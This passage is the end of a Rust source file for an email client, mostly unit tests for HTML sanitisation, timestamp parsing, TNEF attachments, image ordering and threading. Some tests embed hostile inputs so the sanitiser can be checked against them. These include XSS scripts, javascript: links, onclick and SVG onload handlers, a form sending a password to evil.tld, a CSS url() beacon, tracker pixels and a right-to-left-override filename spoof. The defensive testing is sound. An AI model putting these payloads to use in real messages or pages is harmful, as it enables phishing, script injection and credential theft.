            if let Some((_, date_part)) = val.rsplit_once(';') {
                let candidate = date_part.trim();
                if let Some(dt) = mail_parser::DateTime::parse_rfc822(candidate) {
                    return Some(dt.to_timestamp());
                }
                if let Ok(dt) = chrono::DateTime::parse_from_rfc2822(candidate) {
                    return Some(dt.timestamp());
                }
            }
        }
    }
    None
}

/// Convert outgoing HTML into MailMaster's Safe Document AST for zero-WebView composer preview.
pub fn preview_safe_document(raw_html: &str) -> SafeDocument {
    html_to_safe_document(raw_html)
}

#[cfg(test)]
mod tests {
    use super::*;

    #[test]
    fn strips_xss_forms_scripts_and_flags_tracking_pixels() {
        let hostile = r#"
            <html><body>
              <h1>Invoice</h1>
              <script>alert('xss')</script>
              <form action="https://evil.tld/steal"><input name="pw"/></form>
              <p>Click <a href="javascript:alert(1)">bad</a> or <a href="https://example.com">safe</a></p>
              <img src="https://u1234.ct.sendgrid.net/wf/open?upn=abc" width="1" height="1" />
              <img src="https://cdn.example.com/logo.png" alt="Logo" />
            </body></html>
        "#;
        let doc = html_to_safe_document(hostile);
        let html_fb = doc.sanitized_html_fallback.as_deref().unwrap_or("");
        assert!(!html_fb.contains("<script"));
        assert!(!html_fb.contains("<form"));
        assert!(!html_fb.contains("javascript:"));
        assert!(!html_fb.contains("src=\"https://"));
        assert_eq!(doc.blocked_remote_urls.len(), 2);
        assert_eq!(doc.trackers.len(), 1);
        assert!(doc.links.iter().all(|l| !l.href.starts_with("javascript:")));
    }

    #[test]
    fn strips_bidi_rlo_spoofing() {
        let spoofed = "invoice_\u{202E}fdp.exe";
        let (clean, count) = sanitize_bidi(spoofed);
        assert_eq!(count, 1);
        assert_eq!(clean, "invoice_fdp.exe");
    }

    #[test]
    fn sanitizes_outgoing_rich_html_and_strips_scripts() {
        let input = r#"<h1 style="color: #22d3ee; background-image: url(https://evil.tld/p)">Hello</h1><p><strong onclick="alert(1)">Bold</strong> <a href="javascript:alert(2)">bad</a> <a href="https://xtremission.com">good</a></p><script>evil()</script>"#;
        let out = sanitize_outgoing_html(input);
        assert!(out.contains("<h1 style=\"color: #22d3ee\">Hello</h1>"));
        assert!(out.contains("<strong>Bold</strong>"));
        assert!(out.contains("https://xtremission.com"));
        assert!(!out.contains("<script"));
        assert!(!out.contains("onclick"));
        assert!(!out.contains("javascript:"));
        assert!(!out.contains("url("));
    }

    #[test]
    fn recovers_received_timestamp_when_date_header_is_missing() {
        let raw_dateless = concat!(
            "Received: from srvr2.example.com by mail.example.com with LMTP; Wed, 02 Sep 2026 06:00:12 -0500\r\n",
            "From: unifi-access@example.com\r\n",
            "Subject: [UniFi Access] Sentry watch digest\r\n\r\n",
            "Daily digest body.\r\n"
        );
        let parsed = parse_email_bounded(raw_dateless.as_bytes()).expect("parse dateless");
        assert!(!parsed.has_date_header);
        // 2026-09-02 11:00:12 UTC = 1788346812
        assert_eq!(parsed.date_unix, 1_788_346_812);

        let raw_no_dates_at_all = b"From: bot@example.com\r\nSubject: No Date At All\r\n\r\nHi\r\n";
        let parsed2 = parse_email_bounded(raw_no_dates_at_all).expect("parse nodate");
        assert!(!parsed2.has_date_header);
        assert_eq!(parsed2.date_unix, 0);
    }

    #[test]
    fn extracts_single_part_root_winmail_attachment() {
        let raw_tnef = concat!(
            "From: <alice@example.com>\r\n",
            "To: <alice@example.com>\r\n",
            "Subject: Not read: Test\r\n",
            "MIME-Version: 1.0\r\n",
            "Content-Type: application/ms-tnef; name=\"winmail.dat\"\r\n",
            "Content-Transfer-Encoding: base64\r\n",
            "Content-Disposition: attachment; filename=\"winmail.dat\"\r\n",
            "\r\n",
            "eJ8+IgEA\r\n"
        );
        let parsed = parse_email_bounded(raw_tnef.as_bytes()).expect("parse root tnef");
        assert_eq!(parsed.attachments.len(), 1);
        assert_eq!(parsed.attachments[0].filename, "winmail.dat");
        assert_eq!(parsed.attachments[0].declared_mime, "application/ms-tnef");
        assert_eq!(parsed.attachments[0].bytes, vec![0x78, 0x9F, 0x3E, 0x22, 0x01, 0x00]);
    }

    #[test]
    fn preserves_exact_image_order_and_linked_images_inside_tables() {
        let html = r#"
            <table><tbody><tr><td>
                <p>Intro paragraph before first image.</p>
                <a href="https://shop.example.com/deal">
                    <img src="https://cdn.example.com/hero.jpg?a=1&amp;b=2" alt="Hero Banner" width="600" height="300">
                </a>
                <p>Middle text between <img src="https://cdn.example.com/inline.png" alt="Mid"> two images.</p>
                <div><a href="https://shop.example.com/footer"><img src="cid:logo1@example.com" alt="Logo" width="120"></a></div>
                <p>Closing paragraph after all images.</p>
            </td></tr></tbody></table>
        "#;
        let doc = html_to_safe_document(html);
        assert_eq!(doc.ast_version, SAFE_AST_VERSION);

        let kinds: Vec<String> = doc
            .blocks
            .iter()
            .map(|b| match b {
                SafeBlock::Paragraph { runs } => format!(
                    "P:{}",
                    runs.iter().map(|r| r.text.as_str()).collect::<Vec<_>>().join(" ")
                ),
                SafeBlock::ImageBlocked {
                    remote_url,
                    width,
                    height,
                    link_href,
                    ..
                } => format!("IMG:{remote_url}|{width:?}x{height:?}|{link_href:?}"),
                SafeBlock::InlineImage {
                    content_id,
                    width,
                    link_href,
                    ..
                } => format!("CID:{content_id}|{width:?}|{link_href:?}"),
                other => format!("{other:?}"),
            })
            .collect();

        assert_eq!(kinds.len(), 7, "Unexpected block sequence: {kinds:?}");
        assert!(kinds[0].starts_with("P:Intro paragraph before first image."));
        assert_eq!(
            kinds[1],
            "IMG:https://cdn.example.com/hero.jpg?a=1&b=2|Some(600)xSome(300)|Some(\"https://shop.example.com/deal\")"
        );
        assert!(kinds[2].starts_with("P:Middle text between"));
        assert_eq!(kinds[3], "IMG:https://cdn.example.com/inline.png|None×None|None".replace('×', "x"));
        assert!(kinds[4].starts_with("P:two images."));
        assert_eq!(
            kinds[5],
            "CID:logo1@example.com|Some(120)|Some(\"https://shop.example.com/footer\")"
        );
        assert!(kinds[6].starts_with("P:Closing paragraph after all images."));
    }

    #[test]
    fn computes_consistent_rfc5322_thread_key_across_replies() {
        let root_raw = concat!(
            "Message-ID: <Root-001@Example.COM>\r\n",
            "From: alice@example.com\r\n",
            "Subject: Launch Plan\r\n\r\n",
            "Initial note"
        );
        let reply1_raw = concat!(
            "Message-ID: <reply-002@partner.org>\r\n",
            "In-Reply-To: <root-001@example.com>\r\n",
            "From: bob@partner.org\r\n",
            "Subject: Re: Launch Plan\r\n\r\n",
            "Looks good"
        );
        let reply2_raw = concat!(
            "Message-ID: <reply-003@example.com>\r\n",
            "In-Reply-To: <reply-002@partner.org>\r\n",
            "References: <root-001@example.com> <reply-002@partner.org>\r\n",
            "From: alice@example.com\r\n",
            "Subject: Re: Launch Plan (Updated)\r\n\r\n",
            "Thanks!"
        );
        let r0 = parse_email_bounded(root_raw.as_bytes()).unwrap();
        let r1 = parse_email_bounded(reply1_raw.as_bytes()).unwrap();
        let r2 = parse_email_bounded(reply2_raw.as_bytes()).unwrap();

        assert_eq!(r0.compute_thread_key().as_deref(), Some("ref:root-001@example.com"));
        assert_eq!(r1.compute_thread_key().as_deref(), Some("ref:root-001@example.com"));
        assert_eq!(r2.compute_thread_key().as_deref(), Some("ref:root-001@example.com"));
        assert_eq!(r2.references.len(), 2);
    }

    #[test]
    fn sanitize_outgoing_html_preserves_cid_inline_images_and_strips_remote_trackers() {
        let html = concat!(
            "<p>Hello</p>",
            "<img src=\"cid:photo1@xtremission.com\" alt=\"Photo\" style=\"max-width:100%;height:auto;display:block;\">",
            "<img src=\"https://tracker.evil/pixel.gif\" width=\"1\" height=\"1\">",
            "<img src=\"data:image/svg+xml,<svg onload=alert(1)>\">"
        );
        let cleaned = sanitize_outgoing_html(html);
        assert!(cleaned.contains("cid:photo1@xtremission.com"), "got: {cleaned}");
        assert!(cleaned.contains("max-width: 100%") || cleaned.contains("max-width:100%"), "got: {cleaned}");
        assert!(!cleaned.contains("tracker.evil"), "remote img src must be stripped: {cleaned}");
        assert!(!cleaned.contains("data:image"), "data: URI must be stripped: {cleaned}");
    }
}
